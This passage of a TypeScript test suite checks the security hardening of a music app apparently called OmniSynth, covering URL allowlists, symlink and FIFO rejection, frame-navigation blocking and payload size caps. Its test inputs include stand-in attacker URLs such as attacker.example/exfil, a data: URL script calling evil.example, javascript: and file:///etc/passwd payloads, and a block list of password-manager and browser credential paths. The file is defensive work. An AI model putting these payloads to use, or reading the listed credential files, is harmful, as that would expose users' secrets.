  // Prompts longer than the 300-character preview explicitly warn that additional text exists.
  const longPrompt = "Make a chill beat" + " ".repeat(300) + "HIDDEN_TAIL";
  const truncated = formatGenerateConsent({ prompt: longPrompt }, "deep link", false);
  assert.match(truncated, /… \(\d+ chars total\)/);
  assert.equal(truncated.includes("HIDDEN_TAIL"), false);
});

test("dittoApiBase, dittoRouterBase, and validateServiceBaseUrl block plaintext remote HTTP, credentials, and query/fragment", () => {
  const prevApi = process.env.DITTO_API_BASE;
  const prevRouter = process.env.DITTO_ROUTER_BASE;
  try {
    delete process.env.DITTO_API_BASE;
    delete process.env.DITTO_ROUTER_BASE;
    assert.equal(dittoApiBase(), "https://api.heyditto.ai");
    assert.equal(dittoRouterBase(), "https://router.heyditto.ai");

    process.env.DITTO_API_BASE = "http://127.0.0.1:4000/";
    process.env.DITTO_ROUTER_BASE = "https://router.example.com/v1///";
    assert.equal(dittoApiBase(), "http://127.0.0.1:4000");
    assert.equal(dittoRouterBase(), "https://router.example.com/v1");

    for (const bad of [
      "http://evil.example.com",
      "https://user:pass@api.heyditto.ai",
      "https://api.heyditto.ai?leak=1",
      "https://api.heyditto.ai#frag",
      "file:///etc/passwd",
    ]) {
      process.env.DITTO_API_BASE = bad;
      assert.throws(() => dittoApiBase(), `dittoApiBase should reject ${bad}`);
      process.env.DITTO_ROUTER_BASE = bad;
      assert.throws(() => dittoRouterBase(), `dittoRouterBase should reject ${bad}`);
      assert.throws(() => validateServiceBaseUrl(bad, "test"), `validateServiceBaseUrl should reject ${bad}`);
    }
  } finally {
    if (prevApi === undefined) delete process.env.DITTO_API_BASE;
    else process.env.DITTO_API_BASE = prevApi;
    if (prevRouter === undefined) delete process.env.DITTO_ROUTER_BASE;
    else process.env.DITTO_ROUTER_BASE = prevRouter;
  }
});

test("readBoundedResponseText and readBoundedResponseJson enforce Content-Length and streaming size caps", async () => {
  const okRes = new Response(JSON.stringify({ ok: true }), { headers: { "content-type": "application/json" } });
  assert.deepEqual(await readBoundedResponseJson(okRes, 1024), { ok: true });

  const headerTooBig = new Response("small", { headers: { "content-length": "999999" } });
  await assert.rejects(() => readBoundedResponseText(headerTooBig, 1024), /exceeded maximum size/);

  let cancelled = false;
  let pulls = 0;
  const stream = new ReadableStream<Uint8Array>({
    pull(controller) {
      pulls++;
      controller.enqueue(new Uint8Array(600));
    },
    cancel() {
      cancelled = true;
    },
  });
  await assert.rejects(() => readBoundedResponseText(new Response(stream), 1000), /exceeded maximum size/);
  assert.equal(cancelled, true, "oversized stream reader should be cancelled");
  assert.ok(pulls <= 3, "should stop pulling chunks once limit is exceeded");
});

test("resolveAllowedBridgeAttachmentPath, readRegularFileBounded, and readHeydittoCliConfig reject FIFOs, devices, directories, and oversized files", () => {
  const root = mkdtempSync(join(tmpdir(), "omnisynth-regular-"));
  const prevDittoDir = process.env.DITTO_CONFIG_DIR;
  try {
    const home = join(root, "home");
    const safeDir = join(root, "music");
    mkdirSync(home, { recursive: true });
    mkdirSync(safeDir, { recursive: true });

    const okFile = join(safeDir, "notes.txt");
    writeFileSync(okFile, "hello");
    assert.equal(readRegularFileBounded(okFile, 5).toString("utf8"), "hello");
    assert.throws(
      () => readRegularFileBounded(okFile, 4),
      (err: unknown) => err instanceof FileTooLargeError && err.actualBytes === 5 && err.maxBytes === 4,
    );
    assert.throws(() => readRegularFileBounded(safeDir, 1024), /not a regular file/);
    assert.equal(resolveAllowedBridgeAttachmentPath(safeDir, { home }).ok, false);

    if (process.platform === "darwin" || process.platform === "linux") {
      const fifo = join(safeDir, "hang.txt");
      execFileSync("mkfifo", [fifo]);
      assert.equal(resolveAllowedBridgeAttachmentPath(fifo, { home }).ok, false, "FIFO must be rejected before consent/read");
      assert.throws(() => readRegularFileBounded(fifo, 1024), /not a regular file/);
      if (existsSync("/dev/zero")) {
        assert.equal(resolveAllowedBridgeAttachmentPath("/dev/zero", { home }).ok, false, "/dev/zero must be rejected");
        assert.throws(() => readRegularFileBounded("/dev/zero", 1024), /not a regular file/);
      }

      const cliDir = join(root, "cli-fifo");
      mkdirSync(cliDir, { recursive: true });
      execFileSync("mkfifo", [join(cliDir, "config.json")]);
      process.env.DITTO_CONFIG_DIR = cliDir;
      assert.equal(readHeydittoCliConfig(), undefined, "FIFO config.json must not block");
    }

    const cliBig = join(root, "cli-big");
    mkdirSync(cliBig, { recursive: true });
    writeFileSync(join(cliBig, "config.json"), JSON.stringify({ apiKey: "x".repeat(70_000) }));
    process.env.DITTO_CONFIG_DIR = cliBig;
    assert.equal(readHeydittoCliConfig(), undefined, "oversized config.json must be ignored");
  } finally {
    if (prevDittoDir === undefined) delete process.env.DITTO_CONFIG_DIR;
    else process.env.DITTO_CONFIG_DIR = prevDittoDir;
    rmSync(root, { recursive: true, force: true });
  }
});

test("parseGenerateDeepLink validates protocol/action and bounds URL, prompt, and source lengths", () => {
  assert.deepEqual(parseGenerateDeepLink("omnisynth://generate?prompt=house+beat&mode=iterate&source=ditto-desktop"), {
    prompt: "house beat",
    mode: "iterate",
    source: "ditto-desktop",
  });
  assert.equal(parseGenerateDeepLink("https://evil.example/generate?prompt=hi"), null);
  assert.equal(parseGenerateDeepLink("omnisynth://other?prompt=hi"), null);
  assert.equal(parseGenerateDeepLink(`omnisynth://generate?prompt=${"a".repeat(MAX_DEEP_LINK_URL_BYTES)}`), null);

  const bounded = parseGenerateDeepLink(
    `omnisynth://generate?prompt=${"x".repeat(MAX_DEEP_LINK_PROMPT_CHARS + 500)}&mode=invalid&source=${encodeURIComponent(`app\n\r${"s".repeat(MAX_DEEP_LINK_SOURCE_CHARS + 50)}`)}`,
  );
  assert.ok(bounded);
  assert.equal(bounded.prompt.length, MAX_DEEP_LINK_PROMPT_CHARS);
  assert.equal(bounded.mode, undefined);
  assert.equal(bounded.source.length, MAX_DEEP_LINK_SOURCE_CHARS);
  assert.equal(bounded.source.includes("\n"), false);
});

test("isSafeExternalUrl rejects credentialed URLs and unsafe schemes", () => {
  assert.equal(isSafeExternalUrl("https://heyditto.ai/docs"), true);
  assert.equal(isSafeExternalUrl("http://127.0.0.1:8080/status"), true);
  for (const bad of [
    "https://user:pass@heyditto.ai/docs",
    "https://token@heyditto.ai/docs",
    "http://user:@127.0.0.1:8080/",
    "file:///etc/passwd",
    "javascript:alert(1)",
    "",
  ]) {
    assert.equal(isSafeExternalUrl(bad), false, `should reject ${bad}`);
  }
});

test("shared/sanitize blocks SVG image MIMEs and CSS injection in Node/Electron main", () => {
  assert.equal(sanitizeImageMime("image/png"), "image/png");
  assert.equal(sanitizeImageMime("image/svg+xml"), null);
  assert.equal(sanitizeAttachmentMime("image", "image/svg+xml"), null);
  assert.equal(sanitizeAttachmentMime("image", "image/webp; charset=binary"), "image/webp");
  assert.equal(isSafeCssColor("#00ff88"), true);
  assert.equal(isSafeCssColor("#000 url(https://evil.example/track)"), false);
});

test("cli/png handles zero duration and prototype keys without NaN or crashes", () => {
  const cv = new Canvas(64, 32);
  cv.text(0, 0, "constructor __proto__ toString");
  const png = cv.png();
  assert.ok(png.byteLength > 8);
  assert.deepEqual([...png.subarray(0, 4)], [0x89, 0x50, 0x4e, 0x47]);

  const root = mkdtempSync(join(tmpdir(), "omnisynth-png-"));
  try {
    const outPath = join(root, "zero.png");
    const report = {
      file: "zero.wav",
      durationSec: 0,
      target: "headphones",
      profile: "iphone",
      grid: { kind: "seconds", seconds: 1, offset: 0, count: 0 },
      loudness: { integratedLufs: -20, truePeakDb: -1 },
      scores: { overall: 80 },
      findings: [{ kind: "constructor", start: 0, end: 0 }],
    } as unknown as MixcheckReport;
    writeMixcheckPng(outPath, [new Float32Array(256)], 44100, report);
    assert.equal(existsSync(outPath), true);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("Pass 10: Ditto endpoint privacy, device-login URL/timing bounds, noFollow reads, /proc & credential-URL blocks", () => {
  // 1. selectPrivateOmnisynthEndpoint never reuses recording, non-passthrough, or unverified endpoints.
  const endpoints = [
    { id: "ep-rec", slug: "omnisynth-rec", name: "OmniSynth", model: "m1", modelMode: "passthrough", recordEnabled: true },
    { id: "ep-agent", slug: "omnisynth-agent", name: "OmniSynth", model: "m1", modelMode: "agent", recordEnabled: false },
    { id: "ep-unknown", slug: "omnisynth-unk", name: "OmniSynth", model: "m1" },
    { id: "ep-priv", slug: "omnisynth-priv", name: "OmniSynth", model: "m1", modelMode: "passthrough", recordEnabled: false },
  ];
  assert.equal(selectPrivateOmnisynthEndpoint(endpoints, "m1")?.id, "ep-priv");
  assert.equal(selectPrivateOmnisynthEndpoint(endpoints.slice(0, 3), "m1"), undefined);
  assert.equal(selectPrivateOmnisynthEndpoint(endpoints.slice(0, 3), "m1", { id: "ep-unknown", slug: "omnisynth-unk" })?.id, "ep-unknown");
  assert.equal(selectPrivateOmnisynthEndpoint([endpoints[0]], "m1", { id: "ep-rec", slug: "omnisynth-rec" }), undefined);

  // 2. validateDeviceVerificationUrl & clampDeviceLoginTiming enforce trusted Ditto hosts, block credentials, and cap polling bounds.
  assert.equal(validateDeviceVerificationUrl("https://app.heyditto.ai/device?code=ABCD", "https://api.heyditto.ai"), "https://app.heyditto.ai/device?code=ABCD");
  assert.equal(validateDeviceVerificationUrl("https://heyditto.ai/device?code=ABCD", "https://api.heyditto.ai"), "https://heyditto.ai/device?code=ABCD");
  assert.equal(validateDeviceVerificationUrl("https://ditto.internal.example/device?code=ABCD", "https://ditto.internal.example"), "https://ditto.internal.example/device?code=ABCD");
  assert.equal(validateDeviceVerificationUrl("http://127.0.0.1:4000/device", "http://127.0.0.1:4000"), "http://127.0.0.1:4000/device");
  for (const bad of [
    "https://evil.example/device?code=ABCD",
    "https://evilheyditto.ai/device?code=ABCD",
    "https://heyditto.ai.evil.com/device?code=ABCD",
    "https://app.heyditto.ai:8443/device?code=ABCD",
    "http://app.heyditto.ai/device",
    "http://127.0.0.1:4000/device",
    "https://user:pass@app.heyditto.ai/device",
    "file:///Applications/Calculator.app",
    "javascript:alert(1)",
    "",
  ]) {
    assert.throws(() => validateDeviceVerificationUrl(bad, "https://api.heyditto.ai"), `should reject ${bad}`);
  }
  assert.throws(() => validateDeviceVerificationUrl("https://evil.example/device", "https://ditto.internal.example"), "custom API base must reject other hosts");
  assert.deepEqual(clampDeviceLoginTiming(1e9, 1e9), { expiresInSec: 1800, intervalMs: 30_000 });
  assert.deepEqual(clampDeviceLoginTiming(5, 0.1), { expiresInSec: 30, intervalMs: 2000 });
  assert.deepEqual(clampDeviceLoginTiming(undefined, Number.NaN), { expiresInSec: 600, intervalMs: 5000 });

  // 3. readRegularFileBounded with { noFollow: true } refuses symlinks.
  const root = mkdtempSync(join(tmpdir(), "omnisynth-nofollow-"));
  try {
    const target = join(root, "real.json");
    const link = join(root, "link.json");
    writeFileSync(target, '{"ok":true}');
    symlinkSync(target, link);
    assert.equal(readRegularFileBounded(target, 1024, { noFollow: true }).toString("utf8"), '{"ok":true}');
    assert.throws(() => readRegularFileBounded(link, 1024, { noFollow: true }), /symlinks are not allowed/);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }

  // 4. resolveAllowedBridgeAttachmentPath blocks /proc, /sys, password managers, browser profiles, and Group Containers.
  const mockOpts = { home: "/Users/alice", resolveReal: (p: string) => p, isRegularFile: () => true };
  for (const blocked of [
    "/proc/self/environ",
    "/sys/class/net/eth0/address",
    "/Users/alice/Library/Group Containers/2BUA8C4S2C.com.1password/vault.txt",
    "/Users/alice/.config/1Password/vault.txt",
    "/Users/alice/.password-store/work.gpg",
    "/Users/alice/Library/Application Support/1Password/data.txt",
    "/Users/alice/Library/Application Support/Bitwarden/data.json",
    "/Users/alice/Library/Application Support/Arc/User Data/Default/Cookies",
    "/Users/alice/Documents/Login Data",
    "/Users/alice/Documents/key4.db",
  ]) {
    assert.equal(resolveAllowedBridgeAttachmentPath(blocked, mockOpts).ok, false, `should block ${blocked}`);
  }

  // 5. Desktop session & Strudel frame policies block embedded credentials on all URLs.
  const bridgeOrigin = "http://127.0.0.1:41234";
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  assert.equal(isBlockedStrudelFrameRequest("https://user:pass@raw.githubusercontent.com/a.json", "GET", bridgeOrigin), true);
  assert.equal(isBlockedStrudelFrameRequest(`http://user:pass@127.0.0.1:41234/strudel/index.html`, "GET", bridgeOrigin), true);
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "https://user:pass@fonts.googleapis.com/css2", method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
    true,
  );
});

test("Pass 11: Hydra/Strudel subframe navigation escape blocked, top_up_url allowlisted, and credential symlinks rejected", () => {
  const bridgeOrigin = "http://127.0.0.1:41234";
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const hydraUrl = `${bridgeOrigin}/hydra/index.html`;
  const strudelUrl = `${bridgeOrigin}/strudel/index.html`;

  // 1. Frame navigations to data:/blob: and Hydra <-> Strudel self-navigations are blocked.
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "data:text/html,<script>fetch('https://evil.example')</script>", method: "GET", resourceType: "subFrame", frameUrl: hydraUrl, parentFrameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    true,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "blob:null/escape", method: "GET", resourceType: "subFrame", frameUrl: hydraUrl, parentFrameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    true,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: strudelUrl, method: "GET", resourceType: "subFrame", frameUrl: hydraUrl, parentFrameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    true,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: hydraUrl, method: "GET", resourceType: "subFrame", frameUrl: strudelUrl, parentFrameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    true,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "data:text/html,<p>spoof</p>", method: "GET", resourceType: "mainFrame", frameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    true,
  );
  // Unexpected data: frameUrl cannot fall through to Strudel's public HTTPS policy.
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "https://attacker.example/exfil", method: "GET", resourceType: "xhr", frameUrl: "data:text/html,x", parentFrameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    true,
  );
  // Non-frame data:/blob: subresources remain allowed (AttachmentChip images, AudioWorklets).
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "data:image/png;base64,AA==", method: "GET", resourceType: "image", frameUrl: appIndexUrl, bridgeOrigin, appIndexUrl }),
    false,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "blob:http://127.0.0.1:41234/worklet", method: "GET", resourceType: "script", frameUrl: strudelUrl, bridgeOrigin, appIndexUrl }),
    false,
  );

  // 2. isAllowedDesktopFrameNavigation enforces will-frame-navigate rules.
  assert.equal(isAllowedDesktopFrameNavigation({ url: appIndexUrl, isMainFrame: true, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isAllowedDesktopFrameNavigation({ url: "data:text/html,x", isMainFrame: true, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isAllowedDesktopFrameNavigation({ url: hydraUrl, isMainFrame: false, frameUrl: "about:blank", parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isAllowedDesktopFrameNavigation({ url: strudelUrl, isMainFrame: false, frameUrl: "about:blank", parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isAllowedDesktopFrameNavigation({ url: strudelUrl, isMainFrame: false, frameUrl: hydraUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isAllowedDesktopFrameNavigation({ url: "data:text/html,x", isMainFrame: false, frameUrl: hydraUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), false);

  // 3. validateDittoExternalUrl pins optional router links (e.g. top_up_url) to Ditto hosts.
  assert.equal(validateDittoExternalUrl("https://app.heyditto.ai/billing", "https://router.heyditto.ai"), "https://app.heyditto.ai/billing");
  assert.equal(validateDittoExternalUrl("https://evil.example/pay", "https://router.heyditto.ai"), undefined);
  assert.equal(validateDittoExternalUrl("http://app.heyditto.ai/billing", "https://router.heyditto.ai"), undefined);
  assert.equal(validateDittoExternalUrl("javascript:alert(1)", "https://router.heyditto.ai"), undefined);

  // 4. readHeydittoCliConfig & detectDittoDesktop refuse symlinked credential files.
  const root = mkdtempSync(join(tmpdir(), "omnisynth-cred-symlink-"));
  const prevCli = process.env.DITTO_CONFIG_DIR;
  const prevDesktop = process.env.DITTO_DESKTOP_HOME;
  const prevDittoHome = process.env.DITTO_HOME;
  const prevT3Home = process.env.T3CODE_HOME;
  const prevHome = process.env.HOME;
  const prevUserProfile = process.env.USERPROFILE;
  try {
    delete process.env.DITTO_HOME;
    delete process.env.T3CODE_HOME;
    process.env.HOME = root;
    process.env.USERPROFILE = root;
    const outsideCli = join(root, "outside-cli.json");
    writeFileSync(outsideCli, JSON.stringify({ apiKey: "dk_test_" + "a".repeat(20) }));
    const cliDir = join(root, "cli-cfg");
    mkdirSync(cliDir, { recursive: true });
    symlinkSync(outsideCli, join(cliDir, "config.json"));
    process.env.DITTO_CONFIG_DIR = cliDir;
    assert.equal(readHeydittoCliConfig(), undefined, "readHeydittoCliConfig must reject symlinked config.json");

    const symlinkKey = "dk_test_" + "b".repeat(20);
    const outsideDesktop = join(root, "outside-desktop.bin");
    writeFileSync(outsideDesktop, JSON.stringify({ apiKey: symlinkKey, apiBaseUrl: "https://api.heyditto.ai" }));
    const desktopHome = join(root, "desktop-home");
    mkdirSync(join(desktopHome, "userdata", "secrets"), { recursive: true });
    symlinkSync(outsideDesktop, join(desktopHome, "userdata", "secrets", "ditto-account.bin"));
    process.env.DITTO_DESKTOP_HOME = desktopHome;
    assert.equal(detectDittoDesktop()?.account, undefined, "detectDittoDesktop must reject symlinked ditto-account.bin");
    assert.notEqual(detectDittoDesktop()?.account?.apiKey, symlinkKey, "detectDittoDesktop must never return a symlink target credential");

    // When the first home has a symlinked credential, a legitimate regular file in a fallback home is still accepted.
    const fallbackHome = join(root, "fallback-home");
    const legitKey = "dk_test_" + "c".repeat(20);
    mkdirSync(join(fallbackHome, "userdata", "secrets"), { recursive: true });
    writeFileSync(join(fallbackHome, "userdata", "secrets", "ditto-account.bin"), JSON.stringify({ apiKey: legitKey, apiBaseUrl: "https://api.heyditto.ai" }));
    process.env.DITTO_HOME = fallbackHome;
    assert.equal(detectDittoDesktop()?.account?.apiKey, legitKey, "detectDittoDesktop should fall through to a legitimate non-symlink home");
  } finally {
    if (prevCli === undefined) delete process.env.DITTO_CONFIG_DIR;
    else process.env.DITTO_CONFIG_DIR = prevCli;
    if (prevDesktop === undefined) delete process.env.DITTO_DESKTOP_HOME;
    else process.env.DITTO_DESKTOP_HOME = prevDesktop;
    if (prevDittoHome === undefined) delete process.env.DITTO_HOME;
    else process.env.DITTO_HOME = prevDittoHome;
    if (prevT3Home === undefined) delete process.env.T3CODE_HOME;
    else process.env.T3CODE_HOME = prevT3Home;
    if (prevHome === undefined) delete process.env.HOME;
    else process.env.HOME = prevHome;
    if (prevUserProfile === undefined) delete process.env.USERPROFILE;
    else process.env.USERPROFILE = prevUserProfile;
    rmSync(root, { recursive: true, force: true });
  }

  // 5. buildBoundedChatBody validates message/tool shapes and rejects oversized serialized payloads before JSON.stringify.
  const validChat = buildBoundedChatBody({
    provider: "ditto",
    model: "anthropic/claude-sonnet-5.5",
    messages: [{ role: "user", content: "Make a dark house groove" }],
    temperature: 0.7,
    max_tokens: 1024,
  });
  assert.equal(JSON.parse(validChat.serialized).model, "anthropic/claude-sonnet-5.5");
  assert.throws(
    () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [{ role: "user", content: "x".repeat(4096) }] }, 1024),
    /maximum payload size/,
  );
  assert.throws(
    () =>
      buildBoundedChatBody(
        {
          provider: "ditto",
          model: "m",
          messages: [{ role: "user", content: "ok" }],
          tools: [{ type: "function", function: { name: "t", description: "x".repeat(4096), parameters: {} } }],
        },
        1024,
      ),
    /maximum payload size/,
  );
  assert.throws(
    () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [null as never] }),
    /messages\[0\] must be an object/,
  );
  assert.throws(
    () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [{ role: "" as never, content: "x" }] }),
    /messages\[0\]\.role/,
  );
});

test("Pass 12: pre-stringify JSON byte estimator handles escapes/UTF-8 and window.open blocks subframe referrers", () => {
  // 1. Pre-stringify estimator charges escaped JSON UTF-8 byte lengths (not UTF-16 .length)
  // for control characters (6 bytes each), lone surrogates (6 bytes), quotes/backslashes (2 bytes),
  // multibyte UTF-8 (2..4 bytes), and object keys — rejecting BEFORE JSON.stringify allocates.
  const origStringify = JSON.stringify;
  let stringifyCalls = 0;
  JSON.stringify = ((...args: Parameters<typeof JSON.stringify>) => {
    stringifyCalls++;
    return origStringify(...args);
  }) as typeof JSON.stringify;
  try {
    // 300 NUL bytes => 300 UTF-16 code units (< 1024) but 1800 escaped JSON bytes (> 1024).
    assert.throws(
      () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [{ role: "user", content: "\x00".repeat(300) }] }, 1024),
      /maximum payload size/,
    );
    assert.equal(stringifyCalls, 0, "control-character payload must be rejected before JSON.stringify allocates");

    // Control characters in object keys (e.g., tool schema property names) must also be charged escaped cost.
    assert.throws(
      () =>
        buildBoundedChatBody(
          {
            provider: "ditto",
            model: "m",
            messages: [{ role: "user", content: "ok" }],
            tools: [{ type: "function", function: { name: "t", description: "d", parameters: { ["\x01".repeat(250)]: true } } }],
          },
          1024,
        ),
      /maximum payload size/,
    );
    assert.equal(stringifyCalls, 0, "control-character object keys must be rejected before JSON.stringify allocates");

    // 300 lone surrogates => 300 UTF-16 chars (< 1024) but 1800 escaped JSON bytes (> 1024).
    assert.throws(
      () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [{ role: "user", content: "\ud800".repeat(300) }] }, 1024),
      /maximum payload size/,
    );
    assert.equal(stringifyCalls, 0, "lone-surrogate payload must be rejected before JSON.stringify allocates");

    // 400 3-byte BMP UTF-8 chars ("中") => 400 UTF-16 chars (< 1024) but 1200 UTF-8 bytes (> 1024).
    assert.throws(
      () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [{ role: "user", content: "中".repeat(400) }] }, 1024),
      /maximum payload size/,
    );
    assert.equal(stringifyCalls, 0, "multibyte UTF-8 payload must be rejected before JSON.stringify allocates");

    // 600 escaped quotes => 600 UTF-16 chars (< 1024) but 1200 escaped bytes (> 1024).
    assert.throws(
      () => buildBoundedChatBody({ provider: "ditto", model: "m", messages: [{ role: "user", content: '"'.repeat(600) }] }, 1024),
      /maximum payload size/,
    );
    assert.equal(stringifyCalls, 0, "quote-heavy payload must be rejected before JSON.stringify allocates");

    // Appropriately sized non-ASCII / surrogate-pair / escaped text still succeeds.
    const ok = buildBoundedChatBody(
      { provider: "ditto", model: "m", messages: [{ role: "user", content: 'Hello "world" 🎵 café 中文 \n\t' }] },
      1024,
    );
    assert.equal(stringifyCalls, 1);
    assert.ok(Buffer.byteLength(ok.serialized, "utf8") <= 1024);
  } finally {
    JSON.stringify = origStringify;
  }

  // 2. isAllowedDesktopWindowOpen denies window.open/shell.openExternal from untrusted subframes or missing referrers.
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const bridgeOrigin = "http://127.0.0.1:41234";
  const opts = { bridgeOrigin, appIndexUrl };
  assert.equal(isAllowedDesktopWindowOpen("https://heyditto.ai/docs", appIndexUrl, opts), true);
  assert.equal(isAllowedDesktopWindowOpen("https://heyditto.ai/docs", "", opts), false);
  assert.equal(isAllowedDesktopWindowOpen("https://heyditto.ai/docs", undefined, opts), false);
  assert.equal(isAllowedDesktopWindowOpen("https://evil.example/phish", `${bridgeOrigin}/strudel/index.html`, opts), false);
  assert.equal(isAllowedDesktopWindowOpen("https://evil.example/phish", `${bridgeOrigin}/hydra/index.html`, opts), false);
  assert.equal(isAllowedDesktopWindowOpen("https://evil.example/phish", "https://attacker.example/page", opts), false);
  assert.equal(isAllowedDesktopWindowOpen("javascript:alert(1)", appIndexUrl, opts), false);
  assert.equal(isAllowedDesktopWindowOpen("https://user:pass@heyditto.ai/", appIndexUrl, opts), false);
});

test("Pass 13: desktop connection-pinned HTTPS, devtools isolation, inline attachment bytes, audio budget, decodeAudioData, and live onset dedup", async () => {
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const devUrl = "http://localhost:1420";
  const bridgeOrigin = "http://127.0.0.1:41234";
  const strudelUrl = `${bridgeOrigin}/strudel/index.html`;
  const hydraUrl = `${bridgeOrigin}/hydra/index.html`;

  // 1. devtools:// and chrome-extension:// are blocked for /strudel/, /hydra/, and blob: worker origins.
  for (const frameUrl of [strudelUrl, hydraUrl, "blob:http://127.0.0.1:41234/worker-1"]) {
    assert.equal(isBlockedDesktopSessionRequest({ url: "devtools://devtools/bundled/inspector.html", method: "GET", frameUrl, appIndexUrl, bridgeOrigin }), true);
    assert.equal(isBlockedDesktopSessionRequest({ url: "chrome-extension://abcdefghijklmnop/page.html", method: "GET", frameUrl, appIndexUrl, bridgeOrigin }), true);
  }

  // 2. classifyDesktopHttpsRequest skips DNS pinning for trusted app frame requests (proxy/VPN friendly),
  // routes untrusted /strudel/ and unattributed external HTTPS through connection pinning, and blocks /hydra/ & internal hosts.
  assert.equal(classifyDesktopHttpsRequest({ url: "https://fonts.googleapis.com/css2?family=Space+Grotesk", method: "GET", destination: "style", referrer: "", origin: null, appIndexUrl, bridgeOrigin }), "passthrough");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://fonts.gstatic.com/s/spacegrotesk/v1.woff2", method: "GET", destination: "font", referrer: "https://fonts.googleapis.com/", origin: null, appIndexUrl, bridgeOrigin }), "passthrough");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://fonts.googleapis.com/css2?family=Space+Grotesk", method: "GET", destination: "", referrer: "", origin: null, appIndexUrl, bridgeOrigin }), "pinned");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://fonts.gstatic.com/s/spacegrotesk/v1.woff2", method: "GET", destination: "", referrer: "", origin: null, appIndexUrl, bridgeOrigin }), "pinned");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://api.example.com/data.json", method: "GET", referrer: "http://localhost:1420/", origin: "http://localhost:1420", appIndexUrl, devUrl, bridgeOrigin }), "passthrough");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://raw.githubusercontent.com/a/b.json", method: "GET", referrer: strudelUrl, origin: bridgeOrigin, appIndexUrl, bridgeOrigin }), "pinned");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://rebind.example/sample.wav", method: "GET", referrer: "", origin: null, appIndexUrl, bridgeOrigin }), "pinned");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://fonts.googleapis.com/css2", method: "GET", referrer: strudelUrl, origin: bridgeOrigin, appIndexUrl, bridgeOrigin }), "pinned");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://raw.githubusercontent.com/a/b.json", method: "GET", referrer: hydraUrl, origin: null, appIndexUrl, bridgeOrigin }), "block");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://raw.githubusercontent.com/a/b.json", method: "POST", referrer: strudelUrl, origin: bridgeOrigin, appIndexUrl, bridgeOrigin }), "block");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://raw.githubusercontent.com/a/b.json", method: "GET", mode: "navigate", destination: "document", referrer: strudelUrl, appIndexUrl, bridgeOrigin }), "block");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://127.0.0.1/secret", method: "GET", referrer: strudelUrl, appIndexUrl, bridgeOrigin }), "block");
  assert.equal(classifyDesktopHttpsRequest({ url: "https://user:pass@raw.githubusercontent.com/a", method: "GET", referrer: strudelUrl, appIndexUrl, bridgeOrigin }), "block");

  // 3. fetchPinnedPublicHttps enforces DNS validation inside the actual socket lookup (no second unpinned lookup),
  // preserves TLS servername, blocks TTL=0 DNS rebinding to private/loopback/IPv4-mapped/NAT64 IPs, re-validates redirects, and caps size.
  type MockHop = { status: number; headers: Record<string, string>; body: Buffer };
  const makeMockRequestFn = (
    responses: Map<string, MockHop>,
    record: { connects: Array<{ host: string; ip: string; servername?: string; agent?: unknown }> },
  ) => {
    const fn = ((urlArg: string | URL, optsArg: HttpsRequestOptions, cb?: (res: IncomingMessage) => void) => {
      const req = new EventEmitter() as EventEmitter & { destroy: (err?: Error) => unknown; end: () => unknown };
      const u = typeof urlArg === "string" ? new URL(urlArg) : urlArg;
      let destroyed = false;
      req.destroy = (err?: Error) => {
        if (destroyed) return req;
        destroyed = true;
        if (err) queueMicrotask(() => req.emit("error", err));
        return req;
      };
      req.end = () => {
        const lookupFn = optsArg.lookup as (
          hostname: string,
          options: { all?: boolean; family?: number },
          callback: (err: NodeJS.ErrnoException | null, addr: string | Array<{ address: string; family: number }>, family?: number) => void,
        ) => void;
        lookupFn(u.hostname, { all: false }, (err, addr) => {
          if (destroyed) return;
          if (err) {
            req.emit("error", err);
            return;
          }
          const resolvedIp = typeof addr === "string" ? addr : addr[0]?.address ?? "";
          record.connects.push({ host: u.hostname, ip: resolvedIp, servername: optsArg.servername, agent: optsArg.agent });
          const mock = responses.get(u.href) ?? { status: 200, headers: { "content-type": "application/json", "access-control-allow-origin": "*" }, body: Buffer.from('{"ok":true}') };
          const res = new EventEmitter() as EventEmitter & {
            statusCode: number;
            headers: Record<string, string>;
            destroy: () => unknown;
